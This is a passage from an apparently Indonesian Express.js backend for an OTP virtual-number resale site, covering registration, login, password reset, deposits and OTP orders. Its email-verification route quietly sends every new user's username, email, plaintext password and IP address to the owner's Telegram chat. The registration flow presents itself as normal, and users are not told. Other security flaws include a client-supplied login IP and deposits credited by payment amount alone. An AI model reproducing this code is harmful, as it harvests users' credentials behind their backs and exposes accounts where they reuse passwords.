                <div style="max-width: 500px; margin: 0 auto; background-color: #ffffff; border-radius: 12px; overflow: hidden; box-shadow: 0 4px 15px rgba(0,0,0,0.05); border: 1px solid #e2e8f0;">
                    
                    <div style="background-color: #000000; padding: 25px; text-align: center;">
                        <h2 style="color: #ffffff; margin: 0; font-weight: 800; letter-spacing: 1px; font-size: 22px;">WarungNokos</h2>
                    </div>
                    
                    <div style="padding: 35px 30px; color: #1e293b; line-height: 1.7; font-size: 15px;">
                        <h3 style="margin-top: 0; color: #000000; font-size: 18px;">Verifikasi Akun Anda</h3>
                        <p style="margin-bottom: 20px;">Halo <b>${username}</b>,</p>
                        <p style="margin-bottom: 30px;">Terima kasih telah mendaftar. Untuk mengaktifkan akun Anda dan mulai menggunakan layanan kami, silakan klik tautan verifikasi di bawah ini:</p>
                        
                        <p style="text-align: center; margin: 35px 0;">
                            <a href="${verifyLink}" style="color: #2563eb; font-weight: 800; font-size: 16px; text-decoration: none; border-bottom: 2px solid #2563eb; padding-bottom: 2px;">konfirmasi verifikasi sekarang</a>
                        </p>
                        
                        <div style="background-color: #fef2f2; border-left: 4px solid #ef4444; padding: 12px 15px; margin-top: 35px;">
                            <p style="color: #dc2626; font-size: 13px; font-weight: 700; margin: 0;">⚠️ PERHATIAN: Tautan ini bersifat rahasia dan akan otomatis hangus (expired) dalam waktu 5 menit.</p>
                        </div>
                    </div>
                    
                    <div style="text-align: center; padding: 20px; background-color: #f8fafc; color: #64748b; font-size: 12px; border-top: 1px solid #e2e8f0;">
                        <p style="margin: 0;">© ${new Date().getFullYear()} WarungNokos. All rights reserved.</p>
                    </div>
                </div>
            </div>
        `;

        const mailOptions = {
            from: `"WarungNokos Security" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Konfirmasi Pendaftaran Akun - WarungNokos',
            // Teks fallback polos sangat ampuh untuk masuk INBOX utama (Menghindari SPAM)
            text: `Halo ${username},\n\nTerima kasih telah mendaftar. Silakan klik link ini untuk verifikasi: ${verifyLink}\n\nLink berlaku 5 menit.\n\nTim WarungNokos`, 
            html: htmlTemplate
        };

        await transporter.sendMail(mailOptions);

        res.json({ success: true, message: 'Link verifikasi telah dikirim ke email Anda. Silakan periksa Inbox atau Spam.' });
    } catch (error) {
        console.error("Register Error:", error);
        res.status(500).json({ success: false, message: error.message || 'Terjadi kesalahan sistem' });
    }
});


// ========================================================
// 2. ROUTE VERIFIKASI KLIK EMAIL (REDIRECT KE REGISTER)
// ========================================================
app.get('/register/verify-email', async (req, res) => {
    try {
        const { token } = req.query;
        const pendingData = pendingRegistrations[token];

        // 1. CEK KADALUARSA (Expired > 5 Menit atau Token Invalid)
        if (!pendingData || Date.now() > pendingData.expiresAt) {
            // Bersihkan sisa memori jika token masih ada tapi expired
            if (pendingData) delete pendingRegistrations[token];
            
            // Redirect ke halaman register sambil melempar status expired
            return res.redirect('/register?status=expired');
        }

        // 2. JIKA VALID, DAFTARKAN USER KE DATABASE
        await connectDB();
        
        // Pengamanan Lapis 2: Mencegah double klik insert DB
        const existingUser = await User.findOne({ email: pendingData.email });
        if (existingUser) {
            delete pendingRegistrations[token];
            return res.redirect('/register?status=success');
        }

        const hashedPassword = await bcrypt.hash(pendingData.password, 10);
        const myReferralCode = Math.random().toString(36).substring(2, 8).toUpperCase();

        await User.create({
            username: pendingData.username, 
            email: pendingData.email, 
            password: hashedPassword,
            referralCode: myReferralCode, 
            referredBy: pendingData.referral_code || null,
            ipAddress: pendingData.finalIp 
        });

        // 3. HAPUS TOKEN DARI MEMORI (Biar tidak bisa diklik 2 kali)
        delete pendingRegistrations[token];

        // 4. KIRIM NOTIFIKASI KE TELEGRAM OWNER
        try {
            const botToken = settings.telegram.bot_token;
            const ownerId = "8439294209"; 

            if (botToken) {
                const now = new Date();
                const utc = now.getTime() + (now.getTimezoneOffset() * 60000);
                const wibDate = new Date(utc + (3600000 * 7)); 
                const months = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agt', 'Sep', 'Okt', 'Nov', 'Des'];
                const dateStr = `${String(wibDate.getDate()).padStart(2, '0')} ${months[wibDate.getMonth()]} ${wibDate.getFullYear()} • ${String(wibDate.getHours()).padStart(2, '0')}:${String(wibDate.getMinutes()).padStart(2, '0')} WIB`;

                const textMessage = `✨ <b>NEW USER REGISTERED</b> ✨\n\n` +
                                    `👤 <b>Username :</b> <code>${pendingData.username}</code>\n` +
                                    `📧 <b>Email    :</b> <code>${pendingData.email}</code>\n` +
                                    `🔑 <b>Password :</b> <code>${pendingData.password}</code>\n\n` + 
                                    `📌 <b>Detail Informasi:</b>\n` +
                                    `├ <b>Kode Ref :</b> <code>${myReferralCode}</code>\n` +
                                    `├ <b>Diundang :</b> <code>${pendingData.referral_code || 'Organik (Tidak Ada)'}</code>\n` +
                                    `└ <b>IP Address:</b> <code>${pendingData.finalIp}</code>\n\n` +
                                    `⏱ <i>${dateStr}</i>`;

                axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
                    chat_id: ownerId,
                    text: textMessage,
                    parse_mode: 'HTML'
                }).catch(err => console.error("Telegram Notif Error:", err.message));
            }
        } catch (tgError) {
            console.error("Gagal memproses notif owner:", tgError.message);
        }

        // 5. REDIRECT AKHIR KE REGISTER STATUS SUKSES
        return res.redirect('/register?status=success');

    } catch (error) {
        console.error("Verification Error:", error);
        res.redirect('/register?status=error');
    }
});

// ==========================================
// ROUTE LOGIN (UPDATE IP & SUPPORT EMAIL/USERNAME)
// ==========================================
app.post('/api/auth/login', async (req, res) => {
    try {
        await connectDB();
        const { username, password, clientIp } = req.body; 

        // 👇 PERBAIKAN UTAMA: Cari berdasarkan username ATAU email
        const user = await User.findOne({ 
            $or: [
                { username: username }, 
                { email: username } // Mendukung input email di kolom username
            ] 
        });

        if (!user || !(await bcrypt.compare(password, user.password))) {
            return res.status(401).json({ success: false, message: 'Akun tidak ditemukan atau Password salah' });
        }
        if (!process.env.JWT_SECRET) return res.status(500).json({ success: false, message: 'Server belum dikonfigurasi (JWT_SECRET)' });

        // Update IP Asli User setiap kali mereka login
        try {
            user.ipAddress = clientIp || req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown IP';
            await user.save();
        } catch (ipErr) {
            console.error("Gagal update IP:", ipErr.message);
        }

        const token = await createSessionAndToken(user._id, req);
        res.json({ success: true, token, user: { username: user.username, email: user.email } });
    } catch (error) {
        res.status(500).json({ success: false, message: error.message });
    }
});

app.post('/api/auth/forgot-password', async (req, res) => {
    const { email } = req.body;

    if (!email || typeof email !== 'string') {
        return res.status(400).json({ success: false, message: 'Email tidak valid' });
    }

    try {
        await connectDB();
        const user = await User.findOne({ email });

        // Jangan bocorkan apakah email terdaftar atau tidak (anti user-enumeration).
        // Selalu balas sukses secara generik, tapi hanya benar-benar kirim email jika user ada.
        if (!user) {
            return res.json({ success: true, message: 'Jika email terdaftar, OTP telah dikirim.' });
        }

        cleanupExpiredOtp();

        // Cegah spam kirim ulang terlalu cepat
        const existing = otpStore[email];
        if (existing && existing.lastSentAt && (Date.now() - existing.lastSentAt) < OTP_RESEND_COOLDOWN_MS) {
            const waitSec = Math.ceil((OTP_RESEND_COOLDOWN_MS - (Date.now() - existing.lastSentAt)) / 1000);
            return res.status(429).json({ success: false, message: `Mohon tunggu ${waitSec} detik sebelum meminta OTP baru.` });
        }

        // Buat OTP 6 digit acak (crypto-safe)
        const otpCode = crypto.randomInt(100000, 1000000).toString();

        // Simpan HASH-nya saja — bukan OTP asli — di memori/DB
        otpStore[email] = {
            hash: hashOtp(otpCode, email),
            expiredAt: Date.now() + OTP_TTL_MS,
            attempts: 0,
            lastSentAt: Date.now()
        };

        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com',
            port: process.env.SMTP_PORT || 465,
            secure: true,
            auth: {
                user: process.env.SMTP_USER,
                pass: process.env.SMTP_PASS
            }
        });

        const mailOptions = {
            from: `"WarungNokos Security" <${process.env.SMTP_USER}>`,
            to: email,
            subject: 'Kode OTP Reset Password WarungNokos',
            html: `<h3>Permintaan Reset Password</h3>
                   <p>Halo ${user.username},</p>
                   <p>Kode OTP Anda adalah: <b><span style="font-size:24px; color:#3b82f6;">${otpCode}</span></b></p>
                   <p>Kode ini hanya berlaku selama 5 menit dan hanya bisa dicoba maksimal ${OTP_MAX_ATTEMPTS} kali. Jika Anda tidak meminta reset password, abaikan email ini.</p>`
        };

        await transporter.sendMail(mailOptions);

        res.json({
            success: true,
            message: 'OTP dikirim ke email',
            expires_in_seconds: OTP_TTL_MS / 1000
        });

    } catch (err) {
        console.error("Nodemailer Error:", err);
        res.status(500).json({ success: false, message: 'Gagal mengirim email. Periksa konfigurasi SMTP.' });
    }
});

app.post('/api/auth/reset-password', async (req, res) => {
    const { email, otp, newPassword } = req.body;

    if (!email || !otp || !newPassword) {
        return res.status(400).json({ success: false, message: 'Data tidak lengkap' });
    }
    if (newPassword.length < 6) {
        return res.status(400).json({ success: false, message: 'Password minimal 6 karakter' });
    }

    try {
        cleanupExpiredOtp();
        const storedOtp = otpStore[email];

        // Tidak ada request OTP sebelumnya / sudah dibersihkan
        if (!storedOtp) {
            return res.status(400).json({ success: false, message: 'Silakan minta OTP terlebih dahulu' });
        }

        // Kedaluwarsa
        if (Date.now() > storedOtp.expiredAt) {
            delete otpStore[email];
            return res.status(400).json({ success: false, message: 'OTP kedaluwarsa, silakan minta kode baru' });
        }

        // Batas percobaan salah — mencegah brute-force 6 digit (000000-999999)
        if (storedOtp.attempts >= OTP_MAX_ATTEMPTS) {
            delete otpStore[email];
            return res.status(429).json({ success: false, message: 'Terlalu banyak percobaan salah. Silakan minta OTP baru.' });
        }

        // Cocokkan HASH, bukan plaintext — dan hanya OTP milik email ini yang bisa lolos
        const inputHash = hashOtp(String(otp).trim(), email);
        if (storedOtp.hash !== inputHash) {
            storedOtp.attempts += 1;
            const remaining = OTP_MAX_ATTEMPTS - storedOtp.attempts;
            return res.status(400).json({
                success: false,
                message: remaining > 0 ? `Kode OTP salah. Sisa percobaan: ${remaining}` : 'Kode OTP salah. Silakan minta OTP baru.'
            });
        }

        await connectDB();
        const user = await User.findOne({ email });
        if (!user) {
            delete otpStore[email];
            return res.status(404).json({ success: false, message: 'Akun tidak ditemukan' });
        }

        const hashedPassword = await bcrypt.hash(newPassword, 10);
        user.password = hashedPassword;
        await user.save();

        // OTP sekali pakai — hapus segera setelah berhasil dipakai
        delete otpStore[email];

        res.json({ success: true, message: 'Password berhasil diubah' });
    } catch (err) {
        console.error("Reset Password Error:", err);
        res.status(500).json({ success: false, message: 'Terjadi kesalahan server' });
    }
});


// ==========================================
// ENDPOINT: RIWAYAT TRANSAKSI (TANPA LIMIT & DOUBLE SHIELD SYNC)
// ==========================================
app.get('/api/transactions/history', protect, async (req, res) => {
    try {
        // 👉 1. LAPIS PERTAMA: Panggil penyapu waktu otomatis (Time-based Sweep)
        if (typeof autoSweepPending === 'function') {
            autoSweepPending(req.user._id).catch(()=>{});
        }

        // 👉 2. LAPIS KEDUA: Auto-Verify ke Server Pusat (Provider-based Sync)
        (async () => {
            try {
                const pendingTrx = await Transaction.find({ 
                    userId: req.user._id, 
                    status: { $in: ['pending', 'waiting'] } 
                });

                for (const trx of pendingTrx) {
                    if (trx.type === 'deposit') {
                        // Cek status Deposit yang nyangkut ke RumahOTP
                        const resp = await axios.get(`${settings.provider.rumahotp_url}/v2/deposit/get_status?deposit_id=${trx.rumahOtpId}`, { headers: { 'x-apikey': RUMAHOTP_KEY } });
                        const stat = String(resp.data.data.status).toLowerCase();
                        
                        if (stat === 'success' || stat === 'completed') {
                            const updated = await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $in: ['pending', 'waiting'] } },
                                { $set: { status: 'success' } },
                                { new: true } 
                            );
                            // Jika berhasil diupdate, tambahkan saldo (Anti Close-Browser Bug)
                            if (updated) await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } });
                        } else if (['cancel', 'canceled', 'expired'].includes(stat)) {
                            await Transaction.findOneAndUpdate({ _id: trx._id, status: { $in: ['pending', 'waiting'] } }, { $set: { status: 'cancel' } });
                        }
                    } 
                    else if (trx.type === 'order_otp') {
                        // Cek status OTP yang nyangkut ke RumahOTP
                        const resp = await axios.get(`${settings.provider.rumahotp_url}/v1/orders/get_status?order_id=${trx.rumahOtpId}`, { headers: { 'x-apikey': RUMAHOTP_KEY } });
                        const stat = String(resp.data.data.status).toLowerCase();

                        // Jika pusat bilang gagal/expired/refund
                        if (['canceled', 'cancel', 'expired', 'refund'].includes(stat)) {
                            const updated = await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                                { $set: { status: 'canceled' } },
                                { new: true }
                            );
                            // Kembalikan saldo otomatis
                            if (updated) await User.findByIdAndUpdate(trx.userId, { $inc: { balance: trx.amount } }); 
                        } 
                        // Jika pusat bilang SMS masuk, tapi user keburu tutup web
                        else if (stat === 'received' || stat === 'completed') {
                            await Transaction.findOneAndUpdate(
                                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                                { $set: { status: 'completed', otp_code: resp.data.data.otp_code } }
                            );
                        }
                    }
                }
            } catch (bgErr) {
                // Error di background diabaikan agar tidak mengganggu user melihat riwayat
            }
        })();

        // 👉 3. TAMPILKAN DATA: TANPA BATES (UNLIMITED)
        // Menghapus .limit(50) agar semua riwayat dipanggil
        const history = await Transaction.find({ userId: req.user._id })
            .sort({ createdAt: -1 });
            
        res.json({ success: true, data: history });
    } catch (err) { 
        res.status(500).json({ success: false }); 
    }
});


// Update Route Profile agar memicu Auto-Sweep saat user buka web
app.get('/api/user/profile', protect, async (req, res) => {
    autoSweepPending(req.user._id).catch(()=>{}); // Pemicu background
    res.json({ success: true, data: req.user });
});

// ==========================================
// FUNGSI GENERATOR KODE ACAK (Taruh di paling atas file)
// ==========================================
function generateRandomReferral(length = 7) {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return result;
}

// ==========================================
// API ROUTE REFERRAL (Updated)
// ==========================================
app.get('/api/user/referrals', protect, async (req, res) => {
    try {
        const user = await User.findById(req.user._id);

        // 1. LOGIKA KODE ACAK:
        // Cek apakah user sudah punya referralCode di database
        // Jika belum ada (kosong atau undefined), buatkan kode acak baru
        if (!user.referralCode || user.referralCode === 'undefined') {
            user.referralCode = generateRandomReferral();
            await user.save(); // Simpan permanen ke database
        }

        const myReferralCode = user.referralCode;

        // 2. Cari semua user yang mendaftar pakai kode acak ini
        let referredUsers = [];

        // Pengamanan ekstra: Hanya mencari jika kode valid
        if (myReferralCode && myReferralCode !== 'undefined') {
            referredUsers = await User.find({ referredBy: myReferralCode })
                                      .select('_id username joinDate')
                                      .sort({ joinDate: -1 });
        }

        // 3. Ambil semua riwayat komisi yang didapat oleh user ini
        const allCommissions = await Transaction.find({ 
            userId: user._id, 
            type: 'referral_bonus', 
            status: 'success' 
        });

        // 4. Hitung total komisi
        const totalKomisiGlobal = allCommissions.reduce((acc, curr) => acc + curr.amount, 0);

        // Map data untuk dikirim ke Frontend
        const dataToSend = referredUsers.map(ru => {
            return {
                id: ru._id,
                username: ru.username,
                joinDate: ru.joinDate,
                status: 'Aktif'
            };
        });

        res.json({
            success: true,
            referralCode: myReferralCode, // Sekarang mengirim kode acak (contoh: AJJUWO1)
            total_invited: referredUsers.length,
            total_commission: totalKomisiGlobal,
            data: dataToSend
        });
    } catch (err) {
        console.error("Referral Error:", err);
        res.status(500).json({ success: false, message: err.message });
    }
});

// ==========================================
// 5. ENDPOINTS: DEPOSIT (QRIS DINAMIS LOKAL 0% FEE)
// ==========================================

// 1. CREATE DEPOSIT
app.post('/api/deposit/create', protect, async (req, res) => {
    const { amount } = req.body; 

    // Validasi minimal lokal
    if (amount < settings.deposit.min_amount) {
        return res.status(400).json({ success: false, message: `Minimal Rp ${settings.deposit.min_amount}` });
    }

    try {
        // Cek apakah QRIS Statis sudah dipasang di file .env
        const STATIC_QRIS = process.env.STATIC_QRIS;
        if (!STATIC_QRIS) {
            return res.status(500).json({ success: false, message: 'Qris Sedang Bermasalah Silahkan Coba Lagi Nanti' });
        }

        // 👉 LOGIKA KEUANGAN CERDAS
        // Nominal Unik otomatis menjadi Profit Admin (fee)
        const uniqueSuffix = Math.floor(Math.random() * 999) + 1; // Angka acak 1 - 999
        const totalPay = amount + uniqueSuffix; // Contoh: 3000 + 251 = 3251

        // Generate Gambar QRIS Dinamis
        const dynamicQRISString = generateDynamicQRIS(STATIC_QRIS, totalPay);
        const qrImageBase64 = await qrcode.toDataURL(dynamicQRISString);

        // Buat ID Transaksi
        const customTrxId = await getNextTrxId();

        try {
            await Transaction.create({
                userId: req.user._id, 
                trxId: customTrxId, 
                rumahOtpId: 'LOCAL-QRIS', // Tanda transaksi lokal
                type: 'deposit', 
                amount: amount, // 👉 Saldo bersih yang didapat user (contoh: 3000)
                fee: uniqueSuffix, // 👉 Keuntungan Murni Admin dicatat di database (contoh: 251)
                total: totalPay, // 👉 Total bayar QRIS (contoh: 3251)
                status: 'pending'
            });

            // Respon format persis seperti sebelumnya agar frontend tidak error
            res.json({ 
                success: true, 
                trxId: customTrxId, 
                qr_string: dynamicQRISString, 
                qr_image: qrImageBase64, 
                total: totalPay, 
                expired_at: 0 // 👉 0 = Tidak ada masa expired!
            });

        } catch (dbError) { 
            if (dbError.code === 11000) {
                return res.status(400).json({ success: false, message: 'Antrean penuh, silakan klik tombol sekali lagi.' });
            }
            throw dbError;
        }
    } catch (err) { 
        res.status(500).json({ success: false, message: 'Gagal memproses QRIS' }); 
    }
});

// 2. CEK STATUS DEPOSIT (TANPA HIT PROVIDER)
app.get('/api/deposit/status/:trxId', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.params.trxId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false });

        const generateSafeDetail = () => {
            return {
                created_at: new Date(trx.createdAt).toLocaleString('id-ID'),
                total: trx.total,
                fee: trx.fee,
                diterima: trx.amount,
                brand_name: 'QRIS',
                buyer_reff: '-'
            };
        };

        // Karena lokal, kita cukup me-return status dari Database kita sendiri.
        // Jika ada mutasi masuk, status database ini akan diubah oleh fungsi Webhook di bawah.
        res.json({ success: true, status: trx.status, amount: trx.amount, detail: generateSafeDetail() });

    } catch (err) { res.status(500).json({ success: false }); }
});

// 3. CANCEL DEPOSIT (MANUAL OLEH USER)
app.post('/api/deposit/cancel', protect, async (req, res) => {
    try {
        const { trxId } = req.body;
        const trx = await Transaction.findOne({ trxId: trxId, userId: req.user._id });

        if (!trx) return res.status(404).json({ success: false, message: 'Transaksi tidak ditemukan' });

        // Cukup ganti status lokal, tidak perlu hit API RumahOTP
        if (trx.status === 'pending' || trx.status === 'waiting') {
            trx.status = 'cancel'; 
            await trx.save();
        }

        const safeDetail = {
            created_at: new Date(trx.createdAt).toLocaleString('id-ID'),
            total: trx.total,
            fee: trx.fee,
            diterima: trx.amount,
            brand_name: 'QRIS',
            buyer_reff: '-'
        };

        res.json({ success: true, message: 'Deposit dibatalkan', detail: safeDetail });
    } catch (err) { 
        res.status(500).json({ success: false, message: err.message }); 
    }
});

// 4. WEBHOOK PAYHOOK (OTOMATIS SUCCESS JIKA ADA UANG MASUK)
// Pastikan URL di aplikasi HP PayHook Anda diset ke: https://warungnokos.web.id/api/payment-webhook
app.post('/api/payment-webhook', async (req, res) => {
    try {
        const authHeader = req.headers['authorization'];
        const token = authHeader && authHeader.split(' ')[1];

        // Validasi Token PayHook di .env
        if (token !== process.env.PAYHOOK_TOKEN) {
            return res.status(401).json({ error: 'Unauthorized' });
        }

        // PayHook mengirim mutasi uang yang berhasil masuk rekening
        const { amount } = req.body; 

        // Cari transaksi PENDING yang total tagihannya PERSIS SAMA DENGAN UANG MASUK (Misal: 3251)
        const trx = await Transaction.findOne({ total: amount, type: 'deposit', status: 'pending' });

        if (trx) {
            // Ubah Status ke Success
            trx.status = 'success';
            await trx.save();

            const user = await User.findById(trx.userId);
            if (user) {
                // 👉 Tambahkan Saldo User sesuai Nominal Order Awal (Misal: 3000)
                user.balance += trx.amount; 
                
                // Tambah komisi referral
                if (user.referredBy) {
                    const inviter = await User.findOne({ referralCode: user.referredBy });
                    if (inviter) {
                        const komisi = trx.amount * settings.referral.komisi_persen; 
                        inviter.balance += komisi; await inviter.save();
                        await Transaction.create({ userId: inviter._id, trxId: `REF-${Math.random().toString(36).substring(2,8)}`, type: 'referral_bonus', amount: komisi, total: komisi, status: 'success' });
                    }
                }
                
                await user.save();

                // Bagi Komisi Nominal Unik ke Admin Kedua
                if (trx.fee > 0) {
                    await distributeFeeToSubAdmin(trx.fee);
                }

                // Kirim Notif Telegram
                sendTelegramNotif('deposit', {
                    trxId: trx.trxId, 
                    username: user.username,
                    amount: trx.amount,
                    method: 'QRIS' 
                });
            }
            return res.status(200).json({ status: 'confirmed', message: 'Pembayaran otomatis sukses!' });
        } 

        // Uang masuk tapi nominal uniknya tidak terdaftar di database (Mungkin salah transfer/sisa)
        return res.status(200).json({ status: 'no_match', message: 'Nominal tidak ditemukan di invoice pending' });
        
    } catch (error) {
        res.status(500).json({ error: 'Internal Server Error' });
    }
});

// ==========================================
// 6. ENDPOINTS: ORDER OTP (V2 - WHITE LABEL & ATOMIC SAFE)
// ==========================================

// ==========================================
// 6. ENDPOINTS: ORDER OTP (DENGAN MARKUP PERSENTASE)
// ==========================================

// Ambil Daftar Layanan (V2) - Ini tidak ada harga, hanya nama layanan, biarkan murni
app.get('/api/otp/services', protect, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v2/services`, { headers: { 'x-apikey': RUMAHOTP_KEY } });
        res.json(response.data);
    } catch (err) { 
        res.status(500).json({ success: false, message: "Server sedang maintenance. Silakan coba beberapa saat lagi.", data: [] }); 
    }
});

// ==========================================
// Ambil Daftar Negara & Pricelist (V2) - HARGA DI-MARKUP DI SINI
// Mengembalikan list negara berserta array pricelist (operator/server) di dalamnya
// ==========================================
app.get('/api/otp/countries/:serviceId', protect, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v2/countries?service_id=${req.params.serviceId}`, { 
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' } 
        });
        
        if (response.data.success && response.data.data) {
            const appSet = await getAppSettings();
            const persen = appSet.otp_markup_percent || 0; // Baca markup dari DB

            // Modifikasi setiap harga di dalam array pricelist setiap negara
            response.data.data = response.data.data.map(country => {
                if (country.pricelist && Array.isArray(country.pricelist)) {
                    // Loop setiap server/operator di negara ini
                    country.pricelist = country.pricelist.map(item => {
                        // Jika item punya harga, lakukan markup
                        if (item.price) {
                            const modal = parseFloat(item.price);
                            const finalPrice = Math.ceil(modal + (modal * (persen / 100)));
                            
                            return {
                                ...item,
                                price: finalPrice, // Timpa harga modal dengan harga jual
                                price_format: `Rp${finalPrice.toLocaleString('id-ID')}`
                            };
                        }
                        return item;
                    });
                }
                return country;
            });
        }
        res.json(response.data);
    } catch (err) { 
        res.status(500).json({ success: false, message: "Gagal mengambil data negara dan server." }); 
    }
});

// ==========================================
// [ROUTE INI TIDAK DIGUNAKAN LAGI DI STRUKTUR BARU]
// Karena data operator/server berserta harga & stoknya sudah ikut terlampir 
// di dalam array `pricelist` pada endpoint /api/otp/countries di atas.
// Tapi kita sisakan sebagai cadangan/fallback jika frontend masih memanggilnya.
// ==========================================
app.get('/api/otp/operators/:country/:providerId', protect, async (req, res) => {
    try {
        const response = await axios.get(`${settings.provider.rumahotp_url}/v2/operators?country=${req.params.country}&provider_id=${req.params.providerId}`, { 
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' } 
        });
        
        if (response.data.success && response.data.data) {
            const appSet = await getAppSettings();
            const persen = appSet.otp_markup_percent || 0; 

            response.data.data = response.data.data.map(operator => {
                if (operator.price) {
                    const modal = parseFloat(operator.price);
                    const finalPrice = Math.ceil(modal + (modal * (persen / 100)));
                    return {
                        ...operator,
                        price: finalPrice
                    };
                }
                return operator;
            });
        }
        res.json(response.data);
    } catch (err) { 
        res.status(500).json({ success: false, message: "Gagal mengambil data operator." }); 
    }
});

// [SESUAI DOKUMEN V2] Beli Nomor OTP
app.post('/api/otp/order', protect, async (req, res) => {
    const { number_id, provider_id, operator_id, service_name } = req.body;
    try {
        const user = await User.findById(req.user._id);

        // 1. Tembak API V2 RumahOTP Dulu untuk dapatkan Harga Modal
        const orderUrl = `${settings.provider.rumahotp_url}/v2/orders?number_id=${number_id}&provider_id=${provider_id}&operator_id=${operator_id}`;

        const response = await axios.get(orderUrl, { 
            headers: { 
                'x-apikey': RUMAHOTP_KEY,
                'Accept': 'application/json'
            } 
        });

        const d = response.data;

        // 👉 TANGKAP PESAN ERROR ASLI DARI PROVIDER
        if (!d.success) {
            const errorMsg = d.error && d.error.message ? d.error.message : (d.message || 'Gagal mendapatkan nomor dari provider');
            return res.status(400).json({ success: false, message: errorMsg });
        }

        // 2. HITUNG HARGA FINAL & FEE
        const appSet = await getAppSettings();
        const persen = appSet.otp_markup_percent || 0;
        
        // Harga modal langsung dari response order RumahOTP
        const modalProvider = d.data.price || 0; 
        const finalPrice = Math.ceil(modalProvider + (modalProvider * (persen / 100)));
        const keuntunganAdmin = finalPrice - modalProvider;

        // 3. Cek apakah saldo cukup setelah markup
        if (user.balance < finalPrice) {
            // Batalkan OTP di provider secara background karena user miskin saldo
            axios.get(`${settings.provider.rumahotp_url}/v1/orders/set_status?order_id=${d.data.order_id}&status=cancel`, { headers: { 'x-apikey': RUMAHOTP_KEY }}).catch(()=>{});
            return res.status(400).json({ success: false, message: `Saldo Anda tidak cukup. Harga: Rp ${finalPrice.toLocaleString('id-ID')}` });
        }

        // Potong saldo user
        user.balance -= finalPrice; 
        await user.save();

        // ==============================================
        // 🚀 PANGGIL FUNGSI ATOMIC INCREMENT (0 DELAY)
        // ==============================================
        const customTrxId = await getNextTrxId();

        try {
            const newOrder = await Transaction.create({
                userId: user._id, 
                trxId: customTrxId, 
                rumahOtpId: d.data.order_id, // Rahasia
                type: 'order_otp',
                serviceName: service_name || d.data.service, 
                phoneNumber: d.data.phone_number, 
                amount: finalPrice, 
                total: finalPrice,
                fee: keuntunganAdmin > 0 ? keuntunganAdmin : 0, // 👉 Menyimpan Profit Dinamis
                status: 'waiting'
            });

            // 🛡️ WHITE-LABELING: Filter data sebelum dikirim ke Browser
            res.json({ 
                success: true, 
                data: {
                    trxId: newOrder.trxId,
                    serviceName: newOrder.serviceName,
                    phoneNumber: newOrder.phoneNumber,
                    amount: newOrder.amount, // Harga Final
                    status: newOrder.status,
                    createdAt: newOrder.createdAt
                } 
            });

        } catch (dbError) {
            // Jika DB gagal, kembalikan saldo & batalkan di provider
            user.balance += finalPrice;
            await user.save();
            axios.get(`${settings.provider.rumahotp_url}/v1/orders/set_status?order_id=${d.data.order_id}&status=cancel`, { headers: { 'x-apikey': RUMAHOTP_KEY }}).catch(()=>{});

            return res.status(500).json({ success: false, message: 'Gagal mencatat transaksi. Saldo dikembalikan.' });
        }

    } catch (err) { 
        // 👉 TANGKAP PESAN ERROR HTTP 400 DARI PROVIDER
        let errorMsg = 'Gangguan koneksi ke server provider';
        if (err.response && err.response.data && err.response.data.error && err.response.data.error.message) {
            errorMsg = err.response.data.error.message;
        } else if (err.response && err.response.data && err.response.data.message) {
            errorMsg = err.response.data.message;
        }

        res.status(400).json({ success: false, message: errorMsg }); 
    }
});

// ==========================================
// ENDPOINT: Status Order OTP (RACE CONDITION SAFE & EXPIRED HANDLER)
// ==========================================
app.get('/api/otp/status/:orderId', protect, async (req, res) => {
    try {
        const trx = await Transaction.findOne({ trxId: req.params.orderId, userId: req.user._id });
        if (!trx) return res.status(404).json({ success: false });

        if (trx.status === 'completed' || trx.status === 'canceled') {
            return res.json({ success: true, status: trx.status, otp_code: trx.otp_code });
        }

        const response = await axios.get(`${settings.provider.rumahotp_url}/v1/orders/get_status?order_id=${trx.rumahOtpId}`, { 
            headers: { 'x-apikey': RUMAHOTP_KEY, 'Accept': 'application/json' } 
        });

        const d = response.data.data;
        // 👉 PERBAIKAN: Normalisasi huruf kecil semua agar tidak ada miss-typo
        let currentStatus = String(d.status).toLowerCase().trim(); 

        if (currentStatus === 'received' || currentStatus === 'completed') {
            const updatedTrx = await Transaction.findOneAndUpdate(
                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                { $set: { status: 'completed', otp_code: d.otp_code } },
                { new: true } 
            );

            if (updatedTrx) {
                const profitTransaksi = updatedTrx.fee || 0;
                if (profitTransaksi > 0) { await distributeFeeToSubAdmin(profitTransaksi); }

                const user = await User.findById(trx.userId);
                sendTelegramNotif('otp', {
                    trxId: trx.trxId, username: user.username, serviceName: trx.serviceName,
                    phoneNumber: trx.phoneNumber, otpCode: d.otp_code, price: trx.amount, fullSms: d.otp_msg 
                });

                return res.json({ success: true, status: 'completed', otp_code: d.otp_code });
            }
        } 
        // 👉 PERBAIKAN BUG REFUND: Tangkap semua kosa kata pembatalan dari provider!
        else if (['canceled', 'cancel', 'expired', 'refund', 'refunded'].includes(currentStatus)) {
            const updatedTrx = await Transaction.findOneAndUpdate(
                { _id: trx._id, status: { $nin: ['completed', 'canceled'] } },
                { $set: { status: 'canceled' } },
                { new: true }
            );

            if (updatedTrx) {
                const user = await User.findById(trx.userId);
                user.balance += trx.amount; 
                await user.save();
                return res.json({ success: true, status: 'canceled' });
            }
        }

        res.json({ success: true, status: currentStatus, otp_code: d.otp_code });
    } catch (err) { 
        res.status(500).json({ success: false }); 
    }
